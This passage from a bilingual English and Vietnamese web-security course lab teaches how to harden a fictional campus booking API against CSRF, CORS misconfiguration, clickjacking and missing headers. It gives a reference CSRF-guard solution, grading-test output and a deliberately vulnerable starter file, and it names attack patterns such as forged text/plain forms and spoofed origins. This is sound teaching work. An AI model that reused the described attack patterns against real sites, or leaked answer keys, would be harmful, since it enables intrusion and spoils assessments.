  <li><strong>Q2: "Our marketing team wants to embed our schedule widget on a partner site. How do you allow that without exposing the whole app to Clickjacking?"</strong><br><em>Short answer:</em> Never loosen framing globally. Keep <code>CSP: frame-ancestors &apos;none&apos;</code> and <code>X-Frame-Options: DENY</code> on all authenticated/sensitive routes, and carve out a dedicated read-only embed route (<code>/embed/...</code>) with <code>CSP: frame-ancestors &apos;self&apos; https://trusted-partner.example</code> (avoiding deprecated <code>ALLOW-FROM</code> and avoiding any state-changing actions inside the widget).</li>
  <li><strong>Q3: "Why shouldn&apos;t we turn on <code>Strict-Transport-Security: max-age=63072000; includeSubDomains; preload</code> immediately on a brand-new project?"</strong><br><em>Short answer:</em> HSTS is cached by browsers for the entire <code>max-age</code> and applies to every subdomain once <code>includeSubDomains</code> is set. If any subdomain lacks valid HTTPS or if you accidentally emit it on HTTPS localhost, users get hard-locked out; preload removal takes months. Roll out with a short <code>max-age</code> first, audit all subdomains, and only add <code>includeSubDomains</code>/<code>preload</code> after confirming full HTTPS coverage.</li>
</ul>

<h3>✅ Reference solution (read only after finishing)</h3>
<p>Only inspect <code>chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs</code> after you have tried building <code>my-fix.mjs</code> yourself. Here is the 4-part reading map of the reference implementation:</p>
<ul>
  <li><strong>Helpers (top of file):</strong> <code>timingSafeStringEqual</code> (byte-length check + <code>crypto.timingSafeEqual</code>), <code>signCsrfToken</code> / <code>verifyCsrfToken</code> (HMAC-SHA256 bound to <code>sessionId:nonce</code>), and <code>safeDownloadContentType</code> (downgrades active MIME types and dangerous extensions to <code>application/octet-stream</code>).</li>
  <li><strong><code>buildBaseHeaders</code>:</strong> Single source of truth for <code>X-Content-Type-Options</code>, <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>COOP</code>, <code>CORP</code>, <code>X-XSS-Protection: 0</code>, <code>CSP</code> (switching <code>frame-ancestors</code> for embed vs sensitive routes), conditional <code>X-Frame-Options: DENY</code>, conditional HTTPS-only HSTS, and conditional <code>Cache-Control: no-store</code>.</li>
  <li><strong><code>applyStrictPrivateCors</code> &amp; <code>OPTIONS</code> branch:</strong> Exact <code>Set.has(origin)</code> check blocking <code>null</code> and spoofs, always sending <code>Vary: Origin</code>, plus strict preflight validation of method and headers with <code>Access-Control-Max-Age: 600</code>.</li>
  <li><strong><code>verifyCsrfGuard</code>:</strong> Four sequential gates — strict <code>application/json</code> (<code>415</code>) → reject <code>Sec-Fetch-Site: cross-site</code> (<code>403</code>) → exact <code>Origin</code>/<code>Referer</code> allowlist (<code>403</code>) → constant-time match of <code>__Host-csrf</code> cookie against <code>X-CSRF-Token</code> header and HMAC verification (<code>403</code>).</li>
</ul>

<pre><code class="language-javascript">// Exact verifyCsrfGuard from chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs (runs as-is locally)
function verifyCsrfGuard(reqHeaders, session) {
  const ct = (reqHeaders[&apos;content-type&apos;] || &apos;&apos;).split(&apos;;&apos;)[0].trim().toLowerCase();
  if (ct !== &apos;application/json&apos;) {
    return { ok: false, status: 415, error: &apos;UNSUPPORTED_MEDIA_TYPE&apos; };
  }
  const fetchSite = (reqHeaders[&apos;sec-fetch-site&apos;] || &apos;&apos;).toLowerCase();
  if (fetchSite === &apos;cross-site&apos;) {
    return { ok: false, status: 403, error: &apos;CSRF_CROSS_SITE_BLOCKED&apos; };
  }
  const origin = reqHeaders.origin;
  if (origin) {
    if (origin === &apos;null&apos; || !ALLOWED_CORS_ORIGINS.has(origin)) {
      return { ok: false, status: 403, error: &apos;CSRF_ORIGIN_MISMATCH&apos; };
    }
  } else if (reqHeaders.referer) {
    let refOrigin = &apos;&apos;;
    try {
      refOrigin = new URL(reqHeaders.referer).origin;
    } catch {
      return { ok: false, status: 403, error: &apos;CSRF_INVALID_REFERER&apos; };
    }
    if (!ALLOWED_CORS_ORIGINS.has(refOrigin)) {
      return { ok: false, status: 403, error: &apos;CSRF_REFERER_MISMATCH&apos; };
    }
  } else {
    return { ok: false, status: 403, error: &apos;CSRF_MISSING_ORIGIN&apos; };
  }
  const cookies = parseCookies(reqHeaders.cookie || &apos;&apos;);
  const cookieToken = cookies[&apos;__Host-csrf&apos;] || &apos;&apos;;
  const headerToken = reqHeaders[&apos;x-csrf-token&apos;] || &apos;&apos;;
  if (!cookieToken || !headerToken) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_MISSING&apos; };
  }
  if (!timingSafeStringEqual(cookieToken, headerToken)) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_MISMATCH&apos; };
  }
  if (!verifyCsrfToken(headerToken, session.sid, csrfSecret)) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_INVALID_SIGNATURE&apos; };
  }
  return { ok: true };
}</code></pre>

<p>Running the reference solution directly confirms that legitimate SPA transfers succeed, compromised sibling subdomains are blocked, and <code>404</code> keeps full security headers:</p>

<pre><code class="language-bash">node chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs</code></pre>

<div class="out">=== LAB 5 LOI GIAI CHUAN — KIEM CHUNG NHANH ===
Chuyen quyen hop le: status=200, owner=minh@labflow.edu.vn
Subdomain bi XSS (same-site): status=403, body={"error":"CSRF_ORIGIN_MISMATCH"}
Trang 404 van giu ao giap: status=404, nosniff=nosniff, HSTS=true, XFO=DENY</div>

<p>Now run the automated 10-point grading suite against the reference solution (or against your <code>my-fix.mjs</code> after updating the <code>import</code> on lines 7–12 of <code>03-bo-test-cham-diem.mjs</code> as shown above):</p>

<pre><code class="language-bash">node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code></pre>

<div class="out">✔ Test #1 (1.0d) — Cam GET doi trang thai &amp; chan form gia cross-site (1.455917ms)
✔ Test #2 (1.0d) — Chan form enctype="text/plain" gia JSON (0.176875ms)
✔ Test #3 (1.0d) — Chan diem mu same-site subdomain, kiem HMAC token bang timingSafeEqual, cho phep request hop le (0.271459ms)
✔ Test #4 (1.0d) — CORS rieng tu dung Set chinh xac, chan null &amp; bypass prefix/regex, kem Vary: Origin (0.2ms)
✔ Test #5 (1.0d) — Tach CORS public khong credentials &amp; Preflight OPTIONS nghiem ngat (0.143167ms)
✔ Test #6 (1.0d) — Trang bao mat /account/security khoa cung bang frame-ancestors none + XFO DENY + chan iframe (0.097541ms)
✔ Test #7 (1.0d) — Widget /embed/room-schedule chi mo rieng cho doi tac whitelist, khong mo toang (0.089584ms)
✔ Test #8 (1.0d) — HSTS chi gui tren HTTPS, xoa X-Powered-By/Server, tat X-XSS-Protection: 0 (0.078417ms)
✔ Test #9 (1.0d) — Chong MIME Sniffing khi tai tep &amp; chan ro token qua Referer khi dat lai mat khau (0.208833ms)
✔ Test #10 (1.0d) — Day du Permissions-Policy, COOP, CORP, Cache-Control va giu ao giap ca tren trang 404 (0.193375ms)
ℹ tests 10
ℹ suites 0
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 67.495292</div>

<p>Reading the <code>node --test</code> summary above: every green <code>✔</code> confirms one passing test case (a failing case shows <code>✖</code> with the exact <code>assert</code> mismatch), and the <code>ℹ</code> block confirms <code>tests 10</code>, <code>pass 10</code>, and <code>fail 0</code>.</p>

<h3>🚀 Extra challenges (if you want to go further)</h3>
<ol>
  <li><strong>Inspect real HTTP responses with <code>curl -sI</code> on your own machine:</strong> Start the optional local loopback server <code>node chay/sec-5-5-lab/04-server-curl-cuc-bo.mjs</code> (listens strictly on <code>127.0.0.1:18555</code>), then run <code>curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18555/account/security</code> and <code>curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18555/khong-ton-tai</code> in a second terminal (use <code>curl.exe</code> on Windows PowerShell 5.1) to read the raw headers yourself. Stop it with <code>Ctrl+C</code> when done.</li>
  <li><strong>Add an OAuth popup login page without weakening the rest of the app:</strong> Because COOP is a per-document policy enforced on the page that <em>opens</em> the popup, add a login-page route <code>GET /auth/login</code> (serving the HTML page with the "Sign in with Google" popup button) that relaxes only <code>Cross-Origin-Opener-Policy</code> to <code>same-origin-allow-popups</code> while keeping <code>same-origin</code> on <code>/account/security</code> and all other routes. Then add Test #11 to verify <code>Cross-Origin-Opener-Policy</code> on the login-button page (<code>/auth/login</code>) versus sensitive pages — not on the OAuth callback route.</li>
  <li><strong>Test a CSP rollout safely with <code>Content-Security-Policy-Report-Only</code>:</strong> Add a second report-only header pointing to a local collector endpoint <code>POST /api/csp-report</code> that logs violations without blocking users, connecting back to <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>.</li>
</ol>

<h3>🛠 Project Milestone 5 — The Browser-Layer Shield for your capstone project</h3>
<p>Now apply all four Chapter 5 pillars directly to the capstone topic you registered in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a> and <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. You will build a four-layer <strong>Browser-Layer Shield</strong> inside your own repository, extending Milestones 1–4.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Multi-layer CSRF shield</span><span class="lz-v">Eliminate all state-changing GET routes, enforce <code>Content-Type: application/json</code> on JSON APIs, harden cookies with <code>__Host-</code> + <code>SameSite=Lax</code>, and enforce <code>Sec-Fetch-Site</code> + exact <code>Origin</code> + CSRF token on cookie-authenticated mutations.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Exact-origin CORS gate</span><span class="lz-v">Replace any <code>origin: true</code>, wildcard, or regex CORS rule with an environment-driven exact <code>Set</code> allowlist + <code>Vary: Origin</code>; keep public endpoints credential-free and restrict preflight methods/headers.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Route-aware framing policy</span><span class="lz-v">Send <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> on all sensitive/authenticated pages; isolate any intentional embed widget on a read-only route with an explicit partner allowlist.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Full header armor &amp; CI check</span><span class="lz-v">Configure HSTS (HTTPS production only), <code>nosniff</code> + safe attachment downloads, <code>Referrer-Policy</code> (<code>no-referrer</code> on token URLs), <code>Permissions-Policy</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code>, and Nginx <code>always</code> so <code>404</code>/<code>500</code> keep headers; lock it with CI tests.</span></div>
</div>

<h4>What Milestone 5 means for each suggested capstone topic</h4>
<table>
  <thead>
    <tr><th>#</th><th>Capstone topic</th><th>Concrete Milestone 5 deliverables</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — Campus lab-room &amp; equipment booking API</strong></td><td>Multi-layer CSRF on booking cancel/transfer; exact-origin CORS for <code>app.labflow.vn</code>; <code>frame-ancestors &apos;none&apos;</code> on <code>/account/security</code> + narrow partner whitelist on <code>/embed/room-schedule</code>; safe receipt downloads + full headers on 404.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Mini course store &amp; assignment portal</strong></td><td>CSRF token + JSON enforcement on course purchase and grade submission; strict CORS separating public catalog from student grades; block framing on checkout/grading pages; <code>nosniff</code> + <code>application/octet-stream</code> on student assignment downloads.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Campus canteen points wallet</strong></td><td>Zero GET transfers; HMAC CSRF + <code>Sec-Fetch-Site</code> on point transfers and refunds; exact-origin CORS with <code>Cache-Control: no-store</code> on balance routes; <code>frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> on every wallet screen.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Q&amp;A &amp; Markdown notes social app</strong></td><td>CSRF protection on post delete/account settings; exact CORS allowlist separating public feed from private drafts; framing lock on profile/moderation panels; safe attachment download headers and <code>Referrer-Policy: no-referrer</code> on password-reset links.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Clinic booking &amp; patient portal</strong></td><td>CSRF protection on appointment changes and medical record updates; zero wildcard/reflected CORS on patient records + <code>Cache-Control: no-store</code>; <code>frame-ancestors &apos;none&apos;</code> on doctor/patient dashboards; HSTS + <code>nosniff</code> on lab-result PDFs.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Group-project file &amp; link hub</strong></td><td>CSRF protection on share-permission changes and file deletion; strict CORS with <code>Vary: Origin</code>; <code>nosniff</code> + <code>Content-Disposition: attachment</code> + downgrading HTML/SVG/JS uploads to <code>application/octet-stream</code>; <code>Referrer-Policy: no-referrer</code> on secret share-link pages.</td></tr>
    <tr><td>7</td><td><strong>Self-chosen topic</strong></td><td>Map all four layers above onto your own app&apos;s highest-risk mutation, private API, sensitive UI screen, and file download or token URL; document any adapted rule in <code>README.md</code>.</td></tr>
  </tbody>
</table>

<div class="callout ok">
  <p><strong>🎯 Done when (Milestone 5 checklist):</strong></p>
  <ul>
    <li>Your repository contains the hardened browser-layer config (middleware + Nginx snippet if used) and automated regression tests covering CSRF, CORS, framing, and headers (including <code>404</code>) passing green in CI.</li>
    <li><code>docs/milestone-5-browser-shield.md</code> records your Nginx-vs-App header ownership table, before/after <code>curl -sI</code> output from your local/staging build, and any route-specific exceptions (such as OAuth popups or embed widgets).</li>
    <li>You push a commit or tag (e.g., <code>milestone-5-browser-shield</code>) and submit the repo link + tag below this lesson.</li>
  </ul>
</div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-5-5-lab/01-starter-lo-hong.mjs</code> and observe all 7 red lines demonstrating the 10 starter flaws.</li>
    <li>Create <code>chay/sec-5-5-lab/my-fix.mjs</code> by copying the starter structure and implementing the four hardened layers (<code>createHardenedBrowserShieldApp</code>, <code>signCsrfToken</code>, <code>verifyCsrfToken</code>, <code>timingSafeStringEqual</code>).</li>
    <li>Update line 12 (the <code>import</code> block on lines 7–12) of <code>chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> to import from <code>./my-fix.mjs</code> and run <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> until every test turns green.</li>
    <li>Break one defense intentionally — for example, comment out <code>resHeaders[&apos;Vary&apos;] = &apos;Origin&apos;</code> in <code>applyStrictPrivateCors</code> or drop <code>buildBaseHeaders</code> from the <code>404</code> return branch in <code>02-loi-giai-va-chuan.mjs</code> — re-run the test suite to see the exact failing test catch the regression, then restore it.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> reports <code>tests 10</code>, <code>pass 10</code>, <code>fail 0</code> against your own <code>my-fix.mjs</code>, and you have verified that removing one shield immediately flips a test red.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CSRF (Cross-Site Request Forgery)</span><span class="v">An attack that tricks a logged-in user&apos;s browser into sending an unwanted state-changing request with cookies attached.</span></div>
  <div class="kv"><span class="k">Signed Double-Submit Cookie</span><span class="v">A stateless CSRF defense binding an HMAC-signed token to the session and requiring the same token in both a cookie and a custom header.</span></div>
  <div class="kv"><span class="k">Fetch Metadata (Sec-Fetch-Site / Sec-Fetch-Dest)</span><span class="v">Browser-set headers telling the server whether a request is same-origin, same-site, or cross-site, and whether it targets an iframe.</span></div>
  <div class="kv"><span class="k">CORS (Cross-Origin Resource Sharing)</span><span class="v">HTTP response headers that selectively relax the Same-Origin Policy so an exact allowlisted origin can read responses.</span></div>
  <div class="kv"><span class="k">Vary: Origin</span><span class="v">A caching directive ensuring CDNs and proxies never serve one origin&apos;s CORS response to a different origin.</span></div>
  <div class="kv"><span class="k">CSP frame-ancestors</span><span class="v">The modern Content Security Policy directive controlling which parent origins may embed a page inside a frame or iframe.</span></div>
  <div class="kv"><span class="k">HSTS (HTTP Strict Transport Security)</span><span class="v">An HTTPS-only response header instructing browsers to connect strictly over HTTPS for a domain and block downgrade attacks.</span></div>
  <div class="kv"><span class="k">MIME Sniffing &amp; nosniff</span><span class="v">Browser content-type guessing that can turn uploaded text into executable scripts, disabled by <code>X-Content-Type-Options: nosniff</code>.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Browser-layer security rests on four interlocking pillars: CSRF protects <em>writes</em>, CORS controls <em>reads</em>, framing policies protect <em>clicks</em>, and security headers harden transport, MIME handling, referrers, and caching.</li>
  <li>Never trust a single silver bullet: <code>SameSite=Lax</code> has <code>same-site</code> subdomain and GET blind spots, and strict CORS alone does not stop cross-site simple <code>POST</code> forms.</li>
  <li>Always validate CORS origins with an exact <code>Set</code> allowlist plus <code>Vary: Origin</code>; never reflect arbitrary origins or <code>Origin: null</code> with credentials, and keep public <code>*</code> routes credential-free.</li>
  <li>Default every page to <code>CSP: frame-ancestors &apos;none&apos;</code> and <code>X-Frame-Options: DENY</code>, opening narrow read-only partner framing only on dedicated embed routes.</li>
  <li>Centralize security headers in one helper (and use Nginx <code>always</code>) so error responses like <code>404</code> and <code>500</code> never ship unarmored, and emit HSTS strictly over HTTPS.</li>
  <li>Lock all four layers with automated regression tests so a single refactor or proxy tweak can never silently reopen a Chapter 5 hole.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Reference taxonomy linking Chapter 5 controls directly to A01:2025 Broken Access Control and A02:2025 Security Misconfiguration.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP CSRF Prevention Cheat Sheet</span><span class="lc-sub">Complete specification for Signed Double-Submit Cookies, Fetch Metadata, Origin verification, and SameSite limits.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">Official reference on simple requests, preflight OPTIONS, credential rules, Vary: Origin, and Access-Control-Max-Age.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪟</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">Best practices for CSP frame-ancestors, X-Frame-Options fallback, and why JavaScript frame-busters fail under iframe sandbox.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">Production checklist covering HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP/CORP, and deprecated headers to disable.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6797" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6797 — HTTP Strict Transport Security (HSTS)</span><span class="lc-sub">The standard defining HSTS directives and explaining why browsers ignore HSTS headers received over plain HTTP.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Next up: 5.6 — Chapter 5 Quiz (8 scenario questions)</span><span class="lc-sub">Test your instincts on CSRF, CORS, Clickjacking, and Security Headers before moving on to Chapter 6 (SSRF &amp; File Uploads).</span></span>
</a>
<a class="link-card" href="/courses/nginx">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Related course: Nginx</span><span class="lc-sub">Deep dive into reverse-proxy TLS, add_header inheritance, the always keyword, and preventing duplicate headers on a VPS.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.5 · Lab &amp; Mốc dự án 5</span>
<h2>Phá, vá và chấm điểm một API web dính 10 lỗ hổng tầng trình duyệt — rồi dựng Pháo đài Tầng Trình duyệt cho dự án của bạn</h2>
<p class="lead">Qua Bài 5.1 đến Bài 5.4, bạn đã thấy cách trình duyệt tự gắn cookie, thực thi Chính sách Cùng Nguồn (Same-Origin Policy — SOP), dựng khung nhúng (iframe) và tuân theo các header bảo mật HTTP. Ở bài lab tổng hợp Chương 5 này, bạn sẽ ghép cả 4 trụ cột vào một phiếu việc thật: tái hiện 10 lỗ hổng tầng trình duyệt trên ứng dụng LabFlow, vá sạch mà không làm hỏng client hợp lệ, đạt trọn 10/10 trên bộ test chấm điểm tự động và hoàn thành Mốc dự án 5 cho đề tài xuyên suốt của mình.</p>

<h3>Bối cảnh &amp; phiếu việc thật: tăng cứng LabFlow Browser Shield API trước ngày mở cửa cho sinh viên</h3>
<p>Hãy tưởng tượng bạn đang chốt sprint đầu tiên trong nhóm backend cho <strong>LabFlow</strong> — cổng đặt phòng lab và thiết bị trường học. Giao diện React chạy ở <code>https://app.labflow.vn</code>, máy chủ API chạy ở <code>https://api.labflow.vn</code>, còn cổng thông tin câu lạc bộ sinh viên ở <code>https://portal.fptu-club.vn</code> cần nhúng một bảng lịch phòng trống ở chế độ chỉ-đọc (read-only). Ngay trước ngày mở cửa cho sinh viên (go-live), đợt rà soát nội bộ mở một phiếu việc chặn phát hành (release-blocking ticket): API đang dính <strong>10 lỗ hổng phòng thủ tầng trình duyệt (browser-layer defenses)</strong> trải đều cả 4 mảng CSRF, CORS, Clickjacking và HTTP Security Headers.</p>

<p>Bạn có thể hình dung 4 lớp phòng thủ này như <strong>4 trạm gác an ninh của một toà nhà phòng lab</strong>. Trạm 1 (<strong>chống CSRF — giả mạo yêu cầu liên trang</strong>) kiểm tra xem tờ phiếu chuyển quyền phòng có đúng con dấu mật mã do chính sinh viên đóng hay không, thay vì tờ giấy bị kẻ xấu lén nhét vào cặp khi sinh viên bấm link lạ ở quán cà phê. Trạm 2 (<strong>chính sách CORS — chia sẻ tài nguyên khác nguồn</strong>) quy định đúng toà nhà nào được phép nhìn xuyên tấm kính để đọc bảng mã PIN phòng lab riêng tư — tuyệt đối không giơ tấm gương phản chiếu cho mọi người lạ gõ cửa. Trạm 3 (<strong>chống Clickjacking — cướp cú bấm / nhúng khung</strong>) kéo cửa chớp thép đục che kín bảng điều khiển bảo mật để không ai dán nổi tấm kính trong suốt giả nút bấm lên trên, đồng thời chỉ hé đúng một ô cửa sổ nhỏ cho bảng lịch phòng trống đặt ở cổng câu lạc bộ tin cậy. Trạm 4 (<strong>Security Headers — tiêu đề phản hồi bảo mật</strong>) đóng dấu chỉ dẫn chống giả mạo lên vỏ mọi phong bì rời khỏi toà nhà — kể cả tờ báo lỗi <code>404 Not Found</code> — để người đưa thư không bị dụ đi đường thường không mã hoá, không tự đoán kiểu tệp và không làm lộ mã đặt lại mật khẩu ở dòng địa chỉ người gửi.</p>

<div class="callout warn">
  <p><strong>Luật đạo đức &amp; an toàn:</strong> Mọi mô phỏng tấn công trong bài lab này đều chạy hoàn toàn trong tiến trình Node.js hoặc trên máy chủ vòng lặp cục bộ (loopback) của chính bạn tại <code>127.0.0.1</code>. Tuyệt đối không thử form CSRF, thăm dò CORS, nhúng iframe hay quét header lên bất kỳ trang web/API nào bạn không sở hữu hoặc không có văn bản cho phép.</p>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-5-lab-a1.webp" alt="Minh hoạ pháo đài phòng thủ tầng trình duyệt bốn trụ cột của Chương 5: trạm kiểm soát token CSRF đa lớp chặn form giả, cổng danh sách trắng CORS chính xác chặn phản chiếu Origin và Origin null, cửa chớp chống Clickjacking phân tách theo route mở khe nhỏ duy nhất cho đối tác tin cậy, và mái vòm header bảo mật chặn hạ cấp giao thức, đoán MIME và rò rỉ Referer."></p>
<p>Hình minh hoạ trên cho thấy 4 lá chắn ăn khớp với nhau: chống CSRF xác minh ý định thật ở các thao tác <em>ghi</em>, CORS kiểm soát quyền <em>đọc</em> từ nguồn khác, chính sách nhúng khung bảo vệ cú <em>bấm</em> của người dùng, còn bộ header bảo mật chuẩn gia cố đường truyền, kiểu tệp MIME, quyền riêng tư Referer và bộ nhớ đệm (cache) trên mọi phản hồi.</p>

<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 1 · Chống CSRF (Bài 5.1 · Test #1–#3)</div>
      <div class="lz-nsub">Cấm <code>GET</code> đổi trạng thái, chặn form <code>text/plain</code> giả JSON, cứng hoá <code>__Host-sid</code> với <code>SameSite=Lax</code>, ép kiểm <code>Sec-Fetch-Site</code> + <code>Origin</code> chính xác + token CSRF ký HMAC so bằng <code>timingSafeEqual</code>.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 2 · Chính sách CORS (Bài 5.2 · Test #4–#5)</div>
      <div class="lz-nsub">Thay phản chiếu Origin, <code>Origin: null</code> và kiểm tiền tố/regex lỏng lẻo bằng danh sách trắng <code>Set</code> chính xác + <code>Vary: Origin</code>; tách rõ tuyến công khai <code>*</code> (không credentials) khỏi preflight <code>OPTIONS</code> nghiêm ngặt.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 3 · Chống Clickjacking &amp; nhúng khung (Bài 5.3 · Test #6–#7)</div>
      <div class="lz-nsub">Khoá trang nhạy cảm bằng <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> + chặn <code>Sec-Fetch-Dest: iframe</code>, đồng thời chỉ mở riêng <code>/embed/room-schedule</code> cho đối tác trong danh sách trắng.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Trụ cột 4 · Checklist Header bảo mật (Bài 5.4 · Test #8–#10)</div>
      <div class="lz-nsub">Chỉ gửi HSTS trên HTTPS, xoá <code>X-Powered-By</code>/<code>Server</code>, đặt <code>X-XSS-Protection: 0</code>, ép <code>nosniff</code> + tải tệp an toàn, siết <code>Referrer-Policy: no-referrer</code> ở link đặt lại mật khẩu và giữ nguyên áo giáp header trên trang <code>404</code>.</div>
    </div>
  </div>
</div>

<h3>Yêu cầu bài lab (theo thứ tự)</h3>
<p>Toàn bộ tệp lab nằm trong thư mục <code>chay/sec-5-5-lab/</code> và chạy thuần bằng Node.js 22+ không cần cài thêm bất kỳ gói npm nào. Bạn hãy tạo tệp <code>chay/sec-5-5-lab/my-fix.mjs</code> xuất ra đúng 4 hàm <code>createHardenedBrowserShieldApp</code>, <code>signCsrfToken</code>, <code>verifyCsrfToken</code> và <code>timingSafeStringEqual</code>, rồi hoàn thiện đủ 10 yêu cầu đánh số sau:</p>

<ol>
  <li><strong>Cấm GET đổi trạng thái &amp; cứng hoá cookie phiên (Test #1):</strong> Từ chối <code>GET /api/bookings/cancel</code> bằng mã <code>405 Method Not Allowed</code> (giữ nguyên trạng thái <code>ACTIVE</code> của lịch phòng) và chuyển thao tác huỷ lịch sang <code>POST /api/bookings/cancel</code>. Khi đăng nhập, phát cookie <code>__Host-sid=&lt;sid&gt;; Path=/; HttpOnly; Secure; SameSite=Lax</code>.</li>
  <li><strong>Chặn form <code>text/plain</code> giả JSON (Test #2):</strong> Ở mọi tuyến JSON đổi trạng thái, lấy đúng phần MIME thuần của <code>Content-Type</code> và từ chối mọi kiểu khác <code>application/json</code> bằng mã <code>415 Unsupported Media Type</code> — chặn đòn <code>&lt;form method="POST" enctype="text/plain"&gt;</code>.</li>
  <li><strong>Bịt điểm mù <code>same-site</code> bằng kiểm CSRF đa lớp (Test #3):</strong> Sinh token CSRF ký HMAC-SHA256 gắn với mã phiên (<code>nonce.mac</code>), trả trong body JSON của <code>/api/login</code> / <code>/api/csrf-token</code> đồng thời phát cookie host-only <code>__Host-csrf</code> (<code>Path=/; HttpOnly; Secure; SameSite=Lax</code>). Vì <code>__Host-csrf</code> là cookie host-only của riêng <code>api.labflow.vn</code>, <code>document.cookie</code> phía SPA ở <code>app.labflow.vn</code> không nhìn thấy cookie này — SPA lấy token từ body JSON rồi gửi lại trong header <code>X-CSRF-Token</code>, còn cookie chỉ là nửa còn lại của cặp double-submit tự đi kèm yêu cầu (JavaScript không cần đọc được cookie, nên bật hay tắt <code>HttpOnly</code> chỉ là chuyện phụ). Trên mọi thao tác ghi: chặn <code>Sec-Fetch-Site: cross-site</code>, kiểm <code>Origin</code> (hoặc <code>Referer</code> khi thiếu <code>Origin</code>) khớp chính xác <code>https://app.labflow.vn</code> (chặn cả tên miền phụ anh em bị XSS như <code>https://blog.labflow.vn</code>), và so sánh cookie/header cùng chữ ký HMAC bằng <code>crypto.timingSafeEqual</code> (kiểm tra độ dài byte trước).</li>
  <li><strong>Ép danh sách trắng CORS chính xác kèm <code>Vary: Origin</code> (Test #4):</strong> Ở tuyến riêng tư như <code>GET /api/me/bookings</code>, chỉ cho phép origin nằm trong <code>new Set([&apos;https://app.labflow.vn&apos;])</code>. Tuyệt đối không phản chiếu origin bất kỳ, <code>Origin: null</code>, giả tiền tố (<code>https://app.labflow.vn.evil.com</code>), lỗi regex quên thoát dấu chấm (<code>https://appXlabflow.vn</code>) hay bản <code>http://</code> không mã hoá. Luôn gửi kèm <code>Vary: Origin</code>.</li>
